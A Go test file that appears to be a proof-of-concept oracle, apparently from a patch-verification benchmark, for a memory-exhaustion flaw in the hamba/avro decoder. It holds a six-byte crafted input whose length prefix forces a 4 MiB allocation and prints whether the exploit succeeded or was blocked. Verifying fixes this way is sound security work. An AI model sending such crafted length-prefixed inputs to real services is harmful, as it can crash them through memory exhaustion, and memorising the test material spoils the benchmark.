package avro_test

import (
	"bytes"
	"fmt"
	"testing"

	"github.com/hamba/avro/v2"
)

// PoC for CVE-2023-37475 / GHSA-9x44-9pgq-cf45 (avro DoS via attacker-controlled
// length). Reader.readBytes reads a length prefix straight from the input and does
// make([]byte, size) with no upper bound, so a tiny crafted input forces an
// arbitrarily large allocation (the advisory reaches `fatal error: runtime: out of
// memory`). The gold fix adds Config.MaxByteSliceSize (default 1MiB) and rejects any
// declared length above it before allocating.
//
// We declare a 4MiB length behind only a handful of content bytes: safely allocatable
// for the PoC, but well above the fix's 1MiB cap. On the unpatched base the oversized
// buffer is allocated and returned; the patched code rejects it and returns nil.
func TestPocOracleReadBytesUnboundedAllocation(t *testing.T) {
	// varint 0x80 0x80 0x80 0x04 decodes (zig-zag) to 4194304 = 4 MiB.
	data := []byte{0x80, 0x80, 0x80, 0x04, 0x20, 0x20}
	r := avro.NewReader(bytes.NewReader(data), 4)

	got := r.ReadBytes()

	const fixLimit = 1024 * 1024 // Config.MaxByteSliceSize default added by the gold fix
	fmt.Printf("input=%d bytes, declared length -> allocated slice len=%d, reader err=%v\n",
		len(data), len(got), r.Error)

	if len(got) > fixLimit {
		fmt.Printf("%d-byte input forced a %d-byte allocation (>%d) with no length validation -> unbounded allocation DoS\n",
			len(data), len(got), fixLimit)
		fmt.Println("POC_EXPLOIT_SUCCEEDED")
		return
	}
	fmt.Println("oversized length rejected before allocation (Config.MaxByteSliceSize enforced)")
	fmt.Println("POC_BLOCKED")
}
